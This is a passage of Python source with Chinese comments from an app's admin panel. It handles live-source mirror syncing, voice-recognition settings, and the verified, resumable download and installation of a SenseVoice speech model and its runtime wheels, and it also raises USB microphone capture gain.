    面板把用户在网页里填的 m3u 写到 `LIVE_SOURCE_CONF`（0600，桌面进程读不到），
    再写一份 `LIVE_SOURCE_MIRROR`（0644）给电视端。旧安装里镜像可能没写成功，
    结果电视端一直用内置默认源，网络差时还误报「还没配置直播源」。面板每次
    启动都按主配置补一次镜像。
    """
    try:
        with open(LIVE_SOURCE_CONF, encoding="utf-8") as fh:
            data = json.load(fh)
        if not isinstance(data, dict) or not (data.get("m3u") or "").strip():
            return False
        try:
            with open(LIVE_SOURCE_MIRROR, encoding="utf-8") as fh:
                old = json.load(fh)
        except (OSError, ValueError):
            old = None
        if old == data:
            return True
        # 镜像统一走契约包（唯一写镜像的入口，原子写 + 持锁）
        if C_STATE.publish_mirrors("live_source", data):
            log("直播源镜像已同步：%s" % LIVE_SOURCE_MIRROR)
            return True
        return False
    except (OSError, ValueError) as exc:
        log("同步直播源镜像失败：%r" % (exc,))
        return False


VOICE_DEFAULTS = {
    "enabled": True,
    "engine": "auto",
    "http_url": "",
    "http_model": "whisper-1",
    "http_language": "zh",
    "http_api_key": "",
    "http_timeout": 45,
    "response_path": "text",
    "command": "",
    "vosk_model": "",
    # SenseVoice：留空 = /usr/local/share/fnos-tv/sense-voice。模型不再随包，
    # 由面板「语音模型」下载并校验通过后才生效；缺失时一律回落 Vosk。
    "sense_model": "",
    "sense_threads": 3,
    "mock_text": "",
    "device": "",
    "threshold_db": -38,
    "silence_ms": 1200,
    "min_speech_ms": 500,
    "max_seconds": 15,
    "no_speech_timeout": 6,
    # 唤醒词：常驻监听在 wake_word.py，配置和语音输入共用这一份
    "wake_enabled": True,
    "wake_word": "你好飞牛",
    "wake_reply": "主人我在",
    "aec": True,
}
VOICE_KEYS = tuple(VOICE_DEFAULTS)


def voice_conf_path():
    """语音配置给桌面用户自己读：API Key 不能放 @appconf（0600/700）。"""
    conf = read_conf()
    user = conf.get("user") or detect_user()
    home = user_home(user)
    if not home:
        return ""
    return os.path.join(home, ".config", "fnos-desktop", "voice.json")


def read_voice_config():
    path = "/usr/local/share/fnos-tv/voice.json"
    user_path = voice_conf_path()
    if user_path and os.path.isfile(user_path):
        path = user_path
    data = dict(VOICE_DEFAULTS)
    try:
        with open(path, encoding="utf-8") as fh:
            loaded = json.load(fh)
        if isinstance(loaded, dict):
            data.update({k: v for k, v in loaded.items() if k in VOICE_KEYS})
    except (OSError, ValueError):
        pass
    return data


def write_voice_config(data):
    path = voice_conf_path()
    if not path:
        raise OSError("找不到桌面用户的家目录")
    clean = dict(VOICE_DEFAULTS)
    clean.update({k: data[k] for k in VOICE_KEYS if k in data})
    conf = read_conf()
    user = conf.get("user") or detect_user()
    # 审计 2026-12-09（F-07）：旧实现对 ~/.config/fnos-desktop 直接
    # chown/chmod，父目录若是符号链接就把 /etc 交出去了。现在父目录逐级
    # O_NOFOLLOW，属主/权限都作用在 fd 上。
    try:
        pw = pwd.getpwnam(user)
        safe_paths.write_file(path, json.dumps(clean, ensure_ascii=False, indent=2),
                              mode=0o600, uid=pw.pw_uid, gid=pw.pw_gid,
                              dir_mode=0o700, log=log)
    except safe_paths.UnsafePath as exc:
        raise OSError("语音配置目录不安全，已拒绝写入：%s" % exc)
    except (KeyError, OSError) as exc:
        raise OSError("语音配置写入失败：%r" % (exc,))
    return clean


def voice_public_config(data):
    out = {k: data.get(k, VOICE_DEFAULTS[k]) for k in VOICE_KEYS}
    out["api_key_set"] = bool(str(data.get("http_api_key") or ""))
    out["http_api_key"] = ""      # 永远不回传 Key，只告诉页面存没存
    out["sense_ready"] = bool(sense_model_ready())
    out["vosk_ready"] = os.path.isdir(VOICE_VOSK_DIR)
    return out


# ---------------------------------------------------------------------------
# 语音模型：Vosk 随包兜底，SenseVoice 按需下载
#
# 为什么不再随包：SenseVoice int8 模型 239MB + sherpa-onnx 推理库 44MB，打进
# fpk 会让开源包逼近 GitHub 单文件上限，而且绝大多数人只用语音键说几个词，
# 开着 320MB 内存不划算。现在整套改成「面板里点下载」：
#   - Vosk 中文小模型 66MB 仍然随包，装完就能离线用，任何情况下都是兜底；
#   - SenseVoice 下载前先写盘到 .voice-cache/*.part，边下边校验 sha256，
#     校验不过直接删掉重下，不会出现「看着装好、一按识别就解码报错」；
#   - 下载走 4 条连接分段拉（实测单连接 0.4MB/s，4 条合计 1.3MB/s），
#     断点续传按每段已有字节继续，面板重启/断网都不会白下。
# ---------------------------------------------------------------------------
VOICE_ROOT = "/usr/local/share/fnos-tv"
# 下载来的模型和推理库放在隔壁目录：/usr/local/share/fnos-tv 是随包资源
# 每次安装都会重铺（实测升级时整个目录会被删掉重建），250MB 的下载成果
# 放进去等于每次升级让用户重下。这个目录没有任何安装/卸载脚本会碰。
VOICE_STORE = "/usr/local/share/fnos-tv-voice"
VOICE_VOSK_DIR = os.path.join(VOICE_ROOT, "vosk-model-small-cn-0.22")
VOICE_SENSE_DIR = os.path.join(VOICE_STORE, "sense-voice")
VOICE_RUNTIME_DIR = os.path.join(VOICE_STORE, "voice-py")
VOICE_MODEL_CACHE = os.path.join(VOICE_STORE, ".voice-cache")

_HF_MIRROR = "https://hf-mirror.com"
_HF_UPSTREAM = "https://huggingface.co"
_SENSE_REPO = ("/csukuangfj/sherpa-onnx-sense-voice-zh-en-ja-ko-yue-2024-07-17"
               "/resolve/main/")

# 体积与 sha256 都按发布方的文件实测（2026-12-09）。校验只认这里写死的值，
# 不认下载回来的任何元数据——否则改一次源就等于改一次校验基线。
VOICE_SENSE_FILES = (
    {"name": "model.int8.onnx", "kind": "model", "label": "SenseVoice 识别模型",
     "size": 239233841,
     "sha256": "c71f0ce00bec95b07744e116345e33d8cbbe08cef896382cf907bf4b51a2cd51",
     "urls": (_HF_MIRROR + _SENSE_REPO + "model.int8.onnx",
              _HF_UPSTREAM + _SENSE_REPO + "model.int8.onnx")},
    {"name": "tokens.txt", "kind": "model", "label": "词表",
     "size": 315894,
     "sha256": "f449eb28dc567533d7fa59be34e2abca8784f771850c78a47fb731a31429a1dc",
     "urls": (_HF_MIRROR + _SENSE_REPO + "tokens.txt",
              _HF_UPSTREAM + _SENSE_REPO + "tokens.txt")},
    {"name": ("sherpa_onnx-1.13.1-cp311-cp311-manylinux2014_x86_64."
              "manylinux_2_17_x86_64.whl"),
     "kind": "wheel", "label": "sherpa-onnx 推理库（Python 3.11）",
     "size": 4279487,
     "sha256": "2c02f15b3041eeccb1834089c23b4415d49c8ef732c372f5243d816d7ea398aa",
     "urls": ("https://files.pythonhosted.org/packages/9c/28/6f8178968a5f14144fc6e"
              "01b1267422f12e94e00d574a6bd460a1144a36c/"
              "sherpa_onnx-1.13.1-cp311-cp311-manylinux2014_x86_64."
              "manylinux_2_17_x86_64.whl",)},
    {"name": "sherpa_onnx_core-1.13.1-py3-none-manylinux2014_x86_64.whl",
     "kind": "wheel", "label": "ONNX Runtime 运行库",
     "size": 9786767,
     "sha256": "5a348744de328090d7ee82393c5f69fceeecf93273f214a765991a7f03532900",
     "urls": ("https://files.pythonhosted.org/packages/cf/c2/ca2b13dd8263bf5d8633a28"
              "2f6d9177e1818d2ad68874c1984e34356900e/"
              "sherpa_onnx_core-1.13.1-py3-none-manylinux2014_x86_64.whl",)},
)
VOICE_SENSE_TOTAL = sum(f["size"] for f in VOICE_SENSE_FILES)


def sense_model_dir():
    """SenseVoice 目录：面板配置优先，留空用标准目录。"""
    try:
        cfg = read_voice_config()
        d = str(cfg.get("sense_model") or "").strip()
    except Exception:                 # noqa: BLE001 — 读配置失败不该挡住状态查询
        d = ""
    return d or VOICE_SENSE_DIR


def sense_model_ready():
    """模型文件与推理库都在才算「可用」。

    只查 model.int8.onnx 是不够的：上次真机踩过「模型下载完了、sherpa 的
    .so 没解压出来」，按语音键照样报错。两个条件一起判，缺哪个都能给出
    明确提示。
    """
    d = sense_model_dir()
    if not os.path.isfile(os.path.join(d, "model.int8.onnx")):
        return False
    if not os.path.isfile(os.path.join(d, "tokens.txt")):
        return False
    pkg = os.path.join(VOICE_RUNTIME_DIR, "sherpa_onnx")
    if not os.path.isfile(os.path.join(pkg, "__init__.py")):
        return False
    return bool(glob.glob(os.path.join(pkg, "lib", "_sherpa_onnx*.so")))


def _voice_dir_mb(path):
    total = 0
    for root, _dirs, files in os.walk(path):
        for name in files:
            try:
                total += os.path.getsize(os.path.join(root, name))
            except OSError:
                pass
    return total / 1024.0 / 1024.0


def _voice_manifest():
    try:
        with open(os.path.join(sense_model_dir(), "model.json"),
                  encoding="utf-8") as fh:
            data = json.load(fh)
        return data if isinstance(data, dict) else {}
    except (OSError, ValueError):
        return {}


# ---- 下载任务：同一时刻只跑一个，状态放在内存里给页面 1 秒一次地轮询 ----

_VOICE_JOB_LOCK = threading.RLock()
_VOICE_JOB = {
    "state": "idle", "action": "", "step": "", "file": "",
    "done": 0, "total": 0, "pct": 0, "speed": 0, "error": "",
    "ts": 0.0, "started": 0.0,
}
_VOICE_JOB_STOP = threading.Event()
_VOICE_JOB_THREAD = None
_VOICE_SPEED = {"ts": 0.0, "bytes": 0}


def _voice_job_pub():
    with _VOICE_JOB_LOCK:
        out = dict(_VOICE_JOB)
    out["running"] = out["state"] in ("downloading", "verifying", "installing")
    return out


def _voice_job_set(**kw):
    with _VOICE_JOB_LOCK:
        _VOICE_JOB.update(kw)
        _VOICE_JOB["ts"] = time.time()
        total = _VOICE_JOB.get("total") or 0
        if total:
            pct = int(100.0 * _VOICE_JOB.get("done", 0) / total)
            _VOICE_JOB["pct"] = max(0, min(99, pct))
    return _voice_job_pub()


def _voice_job_bytes(n):
    """下载/校验线程的字节进度。速度按最近约 1 秒的窗口算，不做累计平均。"""
    now = time.monotonic()
    with _VOICE_JOB_LOCK:
        _VOICE_JOB["done"] = _VOICE_JOB.get("done", 0) + n
        total = _VOICE_JOB.get("total") or 0
        if total:
            _VOICE_JOB["pct"] = max(0, min(99,
                int(100.0 * _VOICE_JOB["done"] / total)))
        if now - _VOICE_SPEED["ts"] >= 1.0:
            if _VOICE_SPEED["ts"]:
                _VOICE_JOB["speed"] = _VOICE_SPEED["bytes"] / (now - _VOICE_SPEED["ts"])
            _VOICE_SPEED["ts"] = now
            _VOICE_SPEED["bytes"] = 0
        _VOICE_SPEED["bytes"] += n


class _VoiceCancel(Exception):
    pass


def _voice_new_job(action, step, total):
    _VOICE_JOB_STOP.clear()
    with _VOICE_JOB_LOCK:
        _VOICE_JOB.update({
            "state": action, "action": action, "step": step, "file": "",
            "done": 0, "total": total, "pct": 0, "speed": 0, "error": "",
            "ts": time.time(), "started": time.time(),
        })
    _VOICE_SPEED["ts"] = 0.0
    _VOICE_SPEED["bytes"] = 0


def _voice_start(action):
    """起一个后台线程，同一个动作在跑时拒绝重复启动。"""
    global _VOICE_JOB_THREAD
    with _VOICE_JOB_LOCK:
        if _VOICE_JOB.get("state") in ("downloading", "verifying", "installing"):
            raise ValueError("已有任务在跑：%s" % _VOICE_JOB.get("step"))
    target = _voice_download_job if action == "download" else (
        _voice_verify_job if action == "verify" else None)
    if target is None:
        raise ValueError("未知任务：%s" % action)
    _VOICE_JOB_THREAD = threading.Thread(target=target, name="voice-" + action,
                                         daemon=True)
    _VOICE_JOB_THREAD.start()


def _voice_check_stop():
    if _VOICE_JOB_STOP.is_set():
        raise _VoiceCancel()


def _voice_http(url, start, end):
    req = urllib.request.Request(url, headers={
        "Range": "bytes=%d-%d" % (start, end),
        "User-Agent": "fnos-tv-panel/2.4.11",
        "Accept-Encoding": "identity",
    })
    return urllib.request.urlopen(req, timeout=30)


def _voice_fetch_span(urls, start, end, path, on_bytes):
    """取 [start,end] 这一段写到 path；已有内容的长度就是续传起点。

    服务端忽略 Range 直接回 200 时只能从头写：否则会把整段响应追加到旧
    .part 后面，拼出来是一个哈希永远对不上的文件。
    """
    want = end - start + 1
    have = os.path.getsize(path) if os.path.exists(path) else 0
    have = min(have, want)
    if have >= want:
        return
    last = None
    for _round in range(2):           # 一轮正常取，失败再换源/重试一次
        for url in urls:
            _voice_check_stop()
            try:
                with _voice_http(url, start + have, end) as resp:
                    mode = "ab"
                    if have and getattr(resp, "status", 200) == 200:
                        have = 0
                        mode = "wb"
                    with open(path, mode) as fh:
                        while True:
                            _voice_check_stop()
                            chunk = resp.read(65536)
                            if not chunk:
                                break
                            fh.write(chunk)
                            have += len(chunk)
                            on_bytes(len(chunk))
                if have >= want:
                    return
                last = "只取到 %d/%d 字节" % (have, want)
            except _VoiceCancel:
                raise
            except Exception as exc:  # noqa: BLE001 — 换下一个源继续
                last = repr(exc)
    raise RuntimeError("下载中断：%s" % (last or "未知原因"))


def _voice_fetch_file(item):
    """一个文件：小于 8MB 单连接，大文件切 4 段并行。

    分段文件各自续传，拼完才校验；校验不过就整份删掉，绝不留「半个文件」
    让下一次以为已经下好。
    """
    dest = os.path.join(VOICE_MODEL_CACHE, item["name"])
    if os.path.isfile(dest):
        if _voice_sha_ok(dest, item, count=True):
            return
        try:
            os.unlink(dest)
        except OSError:
            pass
    size = item["size"]
    if size <= 8 * 1024 * 1024:
        _voice_fetch_span(item["urls"], 0, size - 1, dest, _voice_job_bytes)
    else:
        parts = 4
        span = (size + parts - 1) // parts
        part_paths = [dest + ".part%d" % i for i in range(parts)]
        import concurrent.futures as _futures
        with _futures.ThreadPoolExecutor(max_workers=parts) as pool:
            jobs = []
            for i, path in enumerate(part_paths):
                lo = i * span
                hi = min(size - 1, lo + span - 1)
                jobs.append(pool.submit(_voice_fetch_span, item["urls"],
                                        lo, hi, path, _voice_job_bytes))
            for job in jobs:
                job.result()
        if os.path.exists(dest):
            os.unlink(dest)
        with open(dest, "wb") as out:
            for path in part_paths:
                with open(path, "rb") as fh:
                    shutil.copyfileobj(fh, out, 1024 * 1024)
        for path in part_paths:
            try:
                os.unlink(path)
            except OSError:
                pass
    got = os.path.getsize(dest) if os.path.isfile(dest) else 0
    if got != size:
        raise RuntimeError("%s 大小不对：%d != %d" % (item["name"], got, size))


def _voice_sha_ok(path, item, count=False):
    """算 sha256 并比对。count=True 时把读到的字节计进进度（重新校验用）。"""
    h = hashlib.sha256()
    with open(path, "rb") as fh:
        while True:
            _voice_check_stop()
            chunk = fh.read(1024 * 1024)
            if not chunk:
                break
            h.update(chunk)
            if count:
                _voice_job_bytes(len(chunk))
    return h.hexdigest() == item["sha256"]


def _voice_extract_wheel(path, dest):
    """解压 wheel 到 voice-py。只收相对路径，挡掉 ../ 与绝对路径。"""
    os.makedirs(dest, exist_ok=True)
    with zipfile.ZipFile(path) as zf:
        for info in zf.infolist():
            name = info.filename
            if name.startswith("/") or ".." in name.split("/"):
                continue
            target = os.path.join(dest, name)
            if info.is_dir():
                os.makedirs(target, exist_ok=True)
                continue
            os.makedirs(os.path.dirname(target), exist_ok=True)
            with zf.open(info) as src, open(target, "wb") as out:
                shutil.copyfileobj(src, out, 1024 * 1024)
            mode = 0o755 if (".so" in name or name.endswith(".so")) else 0o644
            try:
                os.chmod(target, mode)
            except OSError:
                pass


def _voice_install_sense():
    os.makedirs(VOICE_SENSE_DIR, mode=0o755, exist_ok=True)
    for item in VOICE_SENSE_FILES:
        src = os.path.join(VOICE_MODEL_CACHE, item["name"])
        if item["kind"] == "model":
            os.replace(src, os.path.join(VOICE_SENSE_DIR, item["name"]))
        else:
            _voice_extract_wheel(src, VOICE_RUNTIME_DIR)
            try:
                os.unlink(src)
            except OSError:
                pass
    for root, _dirs, files in os.walk(VOICE_SENSE_DIR):
        os.chmod(root, 0o755)
        for name in files:
            os.chmod(os.path.join(root, name), 0o644)
    for root, _dirs, files in os.walk(os.path.join(VOICE_RUNTIME_DIR, "sherpa_onnx")):
        for name in files:
            path = os.path.join(root, name)
            try:
                os.chmod(path, 0o755 if ".so" in name else 0o644)
            except OSError:
                pass
    manifest = {
        "model": "sensevoice",
        "dir": VOICE_SENSE_DIR,
        "files": {f["name"]: f["sha256"] for f in VOICE_SENSE_FILES
                  if f["kind"] == "model"},
        "runtime": {f["name"]: f["sha256"] for f in VOICE_SENSE_FILES
                    if f["kind"] == "wheel"},
        "installed_at": time.strftime("%Y-%m-%d %H:%M:%S"),
        "verified_at": time.strftime("%Y-%m-%d %H:%M:%S"),
        "source": "hf-mirror.com / pypi.org",
    }
    atomic_write(os.path.join(VOICE_SENSE_DIR, "model.json"),
                 json.dumps(manifest, ensure_ascii=False, indent=2), mode=0o644)


def _voice_download_job():
    try:
        os.makedirs(VOICE_MODEL_CACHE, mode=0o755, exist_ok=True)
        _voice_new_job("downloading", "准备下载", VOICE_SENSE_TOTAL)
        # 续传的字节也要算进已下载，否则面板重启接着下时进度条从 0% 起跳，
        # 用户会以为前半小时白下了。
        seeded = 0
        for item in VOICE_SENSE_FILES:
            for suffix in ("", ".part0", ".part1", ".part2", ".part3"):
                path = os.path.join(VOICE_MODEL_CACHE, item["name"] + suffix)
                if os.path.isfile(path):
                    seeded += os.path.getsize(path)
        if seeded:
            with _VOICE_JOB_LOCK:
                _VOICE_JOB["done"] = min(seeded, VOICE_SENSE_TOTAL)
        if sys.version_info[:2] != (3, 11):
            raise RuntimeError("面板 Python 是 %d.%d，SenseVoice 推理库只带 3.11 版"
                               % sys.version_info[:2])
        for item in VOICE_SENSE_FILES:
            _voice_check_stop()
            _voice_job_set(file=item["name"],
                           step="正在下载 %s（%.0fMB）"
                                % (item["label"], item["size"] / 1048576.0))
            _voice_fetch_file(item)
            if not _voice_sha_ok(os.path.join(VOICE_MODEL_CACHE,
                                              item["name"]), item):
                for suffix in ("", ".part0", ".part1", ".part2", ".part3"):
                    try:
                        os.unlink(os.path.join(VOICE_MODEL_CACHE,
                                               item["name"] + suffix))
                    except OSError:
                        pass
                raise RuntimeError("%s 校验失败（sha256 不符），已删除重下"
                                   % item["label"])
        _voice_check_stop()
        _voice_job_set(state="installing", step="正在安装模型文件", pct=99)
        _voice_install_sense()
        with _VOICE_JOB_LOCK:
            _VOICE_JOB.update({"state": "done", "step": "下载完成，校验通过",
                               "pct": 100, "speed": 0, "file": ""})
        log("SenseVoice 模型已下载并通过校验：%s" % VOICE_SENSE_DIR)
    except _VoiceCancel:
        _voice_job_set(state="cancelled", step="已取消", speed=0)
        log("SenseVoice 下载已取消")
    except Exception as exc:           # noqa: BLE001 — 状态要回给页面
        _voice_job_set(state="error", error=str(exc), step="下载失败", speed=0)
        log("SenseVoice 下载失败：%r" % (exc,))


def _voice_verify_job():
    try:
        items = [f for f in VOICE_SENSE_FILES if f["kind"] == "model"]
        total = sum(f["size"] for f in items)
        _voice_new_job("verifying", "正在校验已安装模型", total)
        if not sense_model_ready():
            raise RuntimeError("SenseVoice 还没装全，先下载")
        for item in items:
            _voice_job_set(file=item["name"],
                           step="正在校验 %s" % item["label"])
            path = os.path.join(sense_model_dir(), item["name"])
            if not os.path.isfile(path):
                raise RuntimeError("%s 不存在" % item["name"])
            if not _voice_sha_ok(path, item, count=True):
                man = _voice_manifest()
                man["verify_error"] = "%s sha256 不符" % item["name"]
                atomic_write(os.path.join(sense_model_dir(), "model.json"),
                             json.dumps(man, ensure_ascii=False, indent=2),
                             mode=0o644)
                raise RuntimeError("%s 校验失败：文件已损坏，删掉重新下载"
                                   % item["label"])
        man = _voice_manifest()
        man["verified_at"] = time.strftime("%Y-%m-%d %H:%M:%S")
        man.pop("verify_error", None)
        atomic_write(os.path.join(sense_model_dir(), "model.json"),
                     json.dumps(man, ensure_ascii=False, indent=2), mode=0o644)
        with _VOICE_JOB_LOCK:
            _VOICE_JOB.update({"state": "done", "step": "校验通过", "pct": 100,
                               "speed": 0, "file": ""})
    except _VoiceCancel:
        _voice_job_set(state="cancelled", step="校验已取消", speed=0)
    except Exception as exc:           # noqa: BLE001
        _voice_job_set(state="error", error=str(exc), step="校验失败", speed=0)
        log("SenseVoice 校验失败：%r" % (exc,))


def voice_models_payload():
    cfg = read_voice_config()
    man = _voice_manifest()
    sense_size = _voice_dir_mb(VOICE_SENSE_DIR) if os.path.isdir(VOICE_SENSE_DIR) else 0
    runtime_size = 0
    for name in ("sherpa_onnx", "sherpa_onnx.libs"):
        path = os.path.join(VOICE_RUNTIME_DIR, name)
        if os.path.isdir(path):
            runtime_size += _voice_dir_mb(path)
    free_mb = 0
    try:
        free_mb = shutil.disk_usage(os.path.dirname(VOICE_STORE)).free / 1024.0 / 1024.0
    except OSError:
        pass
    items = [
        {"id": "vosk", "engine": "vosk", "name": "Vosk 中文小模型",
         "desc": "随包内置，装完即用；准确率一般、不带标点，作为兜底",
         "size_mb": round(_voice_dir_mb(VOICE_VOSK_DIR), 0)
         if os.path.isdir(VOICE_VOSK_DIR) else 0,
         "bundled": True, "installed": os.path.isdir(VOICE_VOSK_DIR),
         "verified": True, "verified_at": "", "path": VOICE_VOSK_DIR,
         "download_mb": 0},
        {"id": "sensevoice", "engine": "sensevoice",
         "name": "SenseVoice 多语种（中英日韩粤）",
         "desc": "更准、带标点与数字规范化；模型 239MB + 推理库 14MB，下载后优先使用",
         "size_mb": round(sense_size + runtime_size, 0),
         "download_mb": round(VOICE_SENSE_TOTAL / 1048576.0, 0),
         "bundled": False, "installed": bool(sense_size and sense_model_ready()),
         "verified": bool(sense_model_ready() and man.get("verified_at")),
         "verified_at": man.get("verified_at") or "",
         "verify_error": man.get("verify_error") or "",
         "path": sense_model_dir(), "runtime": os.path.isdir(
             os.path.join(VOICE_RUNTIME_DIR, "sherpa_onnx"))},
    ]
    engine = str(cfg.get("engine") or "auto")
    if engine == "auto":
        if str(cfg.get("http_url") or "").strip():
            effective = "http"
        elif sense_model_ready():
            effective = "sensevoice"
        else:
            effective = "vosk"
    else:
        effective = engine
    return {"ok": True, "items": items, "job": _voice_job_pub(),
            "engine": engine, "effective": effective,
            "free_mb": round(free_mb, 0), "root": VOICE_STORE,
            "threads": int(cfg.get("sense_threads") or 3)}


def voice_migrate_legacy():
    """把 1.11 随包带的 SenseVoice 模型搬到新目录，别让老用户重下 239MB。

    1.11 把模型放在 /usr/local/share/fnos-tv/sense-voice（随包），2.4.11 起
    改到 fnos-tv-voice/sense-voice（升级不重铺）。目录搬过去之后，面板会显示
    「已安装 · 待校验」，点一下重新校验就有 sha256 结论；搬不动就留在原地，
    只是需要重新下载。推理库不搬：ASR 服务的 sys.path 两个目录都认。
    """
    old = os.path.join(VOICE_ROOT, "sense-voice")
    if not os.path.isdir(old) or os.path.isdir(VOICE_SENSE_DIR):
        return ""
    if not os.path.isfile(os.path.join(old, "model.int8.onnx")):
        return ""
    try:
        os.makedirs(VOICE_STORE, mode=0o755, exist_ok=True)
        shutil.move(old, VOICE_SENSE_DIR)
        for root, _dirs, files in os.walk(VOICE_SENSE_DIR):
            os.chmod(root, 0o755)
            for name in files:
                os.chmod(os.path.join(root, name), 0o644)
        man = {"model": "sensevoice", "dir": VOICE_SENSE_DIR,
               "migrated_from": old,
               "migrated_at": time.strftime("%Y-%m-%d %H:%M:%S")}
        atomic_write(os.path.join(VOICE_SENSE_DIR, "model.json"),
                     json.dumps(man, ensure_ascii=False, indent=2), mode=0o644)
        log("旧版 SenseVoice 模型已搬到 %s，不用重新下载" % VOICE_SENSE_DIR)
        return VOICE_SENSE_DIR
    except Exception as exc:          # noqa: BLE001 — 搬不动就让用户重下
        log("旧版 SenseVoice 模型搬迁失败（%r），保留在原目录" % (exc,))
        return ""


def voice_model_delete():
    freed = 0.0
    for path in (VOICE_SENSE_DIR, VOICE_MODEL_CACHE,
                 os.path.join(VOICE_RUNTIME_DIR, "sherpa_onnx"),
                 os.path.join(VOICE_RUNTIME_DIR, "sherpa_onnx.libs")):
        if os.path.isdir(path):
            freed += _voice_dir_mb(path)
            shutil.rmtree(path, ignore_errors=True)
    for path in glob.glob(os.path.join(VOICE_RUNTIME_DIR,
                                       "sherpa_onnx-*.dist-info")):
        shutil.rmtree(path, ignore_errors=True)
    log("已删除 SenseVoice 模型与推理库（释放 %.0fMB）" % freed)
    return round(freed, 0)


def voice_model_use(engine):
    """把引擎切到目标模型；SenseVoice 未装时明确拒绝，而不是静默回落。"""
    cfg = read_voice_config()
    datas = {"engine": engine}
    if engine == "sensevoice":
        if not sense_model_ready():
            raise ValueError("SenseVoice 还没下载完，先在「语音模型」里点下载")
        datas["sense_model"] = sense_model_dir()
    if engine == "vosk" and not str(cfg.get("vosk_model") or "").strip():
        datas["vosk_model"] = VOICE_VOSK_DIR
    merged = dict(cfg)
    merged.update(datas)
    write_voice_config(merged)
    return engine


MIC_GAIN_CACHE = {"at": 0.0}


def _usb_alsa_cards():
    """`/proc/asound/cards` 里 USB 声卡的索引。

    不能用 pactl 找：面板进程是 root，没有桌面的 XDG_RUNTIME_DIR，连不上
    用户的 PulseAudio，列表永远是空的。内核这张表谁都能读。
    """
    out = []
    try:
        text = open("/proc/asound/cards", encoding="utf-8", errors="replace").read()
    except OSError:
        return out
    for block in text.split("\n "):
        m = re.match(r"\s*(\d+)\s*\[[^]]*\]:\s*([^\n]*)", block)
        if not m:
            continue
        if "USB" in m.group(2).upper() or "USB-Audio" in block.upper():
            out.append(int(m.group(1)))
    return out


def _mic_boost_impl(force=False):
    """把 USB 麦克风的硬件录音增益推到顶（调用者身份决定权限）。

    实测这台机器的 PCM2902：`Mic Capture Volume` 出厂停在 0/16（0dB），
    而它最高能给 +23.8dB —— 等于拾音一直踩在最低档，音响放出来的声音进
    麦克风只剩 -50dB 上下，唤醒词自然听不见。这个控件只有 root 能写，
    桌面跑在普通用户下改不动，所以由面板（root）补这一刀。
    按 numid 写，不按控件名：名字带不带 index、Simplify 后的别名都容易对不上，
    第一次就是这么失败的（「Unable to find simple control」）。
    """
    if not force and time.time() - MIC_GAIN_CACHE["at"] < 30:
        return
    # 只有真写进去了才算数：面板刚起来时声卡可能还在初始化，amixer 打不开，
    # 那次失败不能也缓存 30 秒，否则就一直停在 0dB 不动。
    wrote = 0
    for idx in _usb_alsa_cards():
        rc, text = run(["amixer", "-c", str(idx), "contents"], timeout=10)
        if rc != 0:
            continue
        numid = None
        for block in text.split("numid=")[1:]:
            head, _, rest = block.partition("\n")
            if "iface=MIXER" not in head:
                numid = None
                continue
            m = re.match(r"(\d+)", head)
            numid = m.group(1) if m else None
            if numid is None:
                continue
            ctrl = head.split("name=", 1)[1] if "name=" in head else ""
            if "Capture" not in ctrl and "Mic" not in ctrl:
                continue
            if "Volume" in ctrl and "INTEGER" in rest:
                mx = re.search(r"max=(\d+)", rest)
                if mx:
                    if run(["amixer", "-c", str(idx), "cset", "numid=%s" % numid,
                            mx.group(1)], timeout=10)[0] == 0:
                        wrote += 1
            elif "Switch" in ctrl and "BOOLEAN" in rest:
                if run(["amixer", "-c", str(idx), "cset", "numid=%s" % numid,
                        "on"], timeout=10)[0] == 0:
                    wrote += 1
    if wrote:
        MIC_GAIN_CACHE["at"] = time.time()
    return wrote


def boost_mic_capture_gain(force=False):
    """面板侧入口：先以包用户身份自己试（面板已加入 audio 组），不行再经 helper。

    用户已拍板：优先「面板用户加入 audio 组」，真机上校验不过再交给 helper。
    以 root 运行时（安装期）直接走实现。
    """
    if not am_root():
        try:
            wrote = _mic_boost_impl(force)
        except Exception as exc:                   # noqa: BLE001
            log("麦克风增益（普通用户）失败：%r" % (exc,))
            wrote = 0
        if wrote:
            return wrote
        helper("mic-boost", timeout=40)
        return 0
    return _mic_boost_impl(force)


def voice_patch(current, data):
    try:
        boost_mic_capture_gain()
    except Exception:
        pass
    patch = {}
    for key in ("engine", "http_url", "http_model", "http_language",
                "response_path", "command", "vosk_model", "sense_model",
                "mock_text", "device", "wake_word", "wake_reply"):
        if key in data:
            patch[key] = str(data[key]).strip()
    for key in ("enabled", "wake_enabled", "aec"):
        if key in data:
            patch[key] = bool(data[key])
    word = str(patch.get("wake_word", current.get("wake_word")) or "").strip()
    if len(word) < 2 or len(word) > 12:
        raise ValueError("唤醒词要 2~12 个字")
    reply = str(patch.get("wake_reply", current.get("wake_reply")) or "").strip()
    if len(reply) > 24:
        raise ValueError("唤醒回应语最多 24 个字")
    engine = str(patch.get("engine", current.get("engine")) or "auto")
    if engine not in ("auto", "http", "command", "vosk", "sensevoice", "mock"):
        raise ValueError("引擎必须是 auto/http/command/vosk/sensevoice/mock")
    url = str(patch.get("http_url", current.get("http_url")) or "").strip()
    if url and not (url.startswith("http://") or url.startswith("https://")):
        raise ValueError("识别服务地址只支持 http/https")
    if engine == "http" and not url:
        raise ValueError("选了 HTTP 引擎，必须填 /v1/audio/transcriptions 地址")
    if engine == "command" and not str(patch.get("command", current.get("command")) or "").strip():
        raise ValueError("选了命令引擎，必须填命令模板（用 {wav} 占位）")
    # Vosk 是兜底：目录留空就直接指向随包内置那份。以前这里非让人手填，
    # 而输入框的 placeholder 还是旧路径，照着填必然加载失败。
    vosk_dir = str(patch.get("vosk_model", current.get("vosk_model")) or "").strip()
    if engine == "vosk" and not vosk_dir:
        if os.path.isdir(VOICE_VOSK_DIR):
            patch["vosk_model"] = VOICE_VOSK_DIR
        else:
            raise ValueError("随包 Vosk 模型缺失，请重新安装本应用")
    if engine == "sensevoice" and not sense_model_ready():
        raise ValueError("SenseVoice 还没下载完：请先到「语音模型」里点下载，"
                         "或者把引擎选回 Vosk")
    nums = {
        "http_timeout": (5, 120), "threshold_db": (-80, 0), "silence_ms": (300, 5000),
        "min_speech_ms": (200, 5000), "max_seconds": (3, 60),
        "no_speech_timeout": (2, 30), "sense_threads": (1, 8),
    }
    for key, (lo, hi) in nums.items():
        if key in data:
            try:
                val = int(float(data[key]))
            except (TypeError, ValueError):
                raise ValueError("%s 必须是数字" % key)
            if not lo <= val <= hi:
                raise ValueError("%s 超出范围 %s..%s" % (key, lo, hi))
            patch[key] = val
    if "http_api_key" in data:
        key_val = str(data["http_api_key"] or "")
        if key_val == "__CLEAR__":
            patch["http_api_key"] = ""
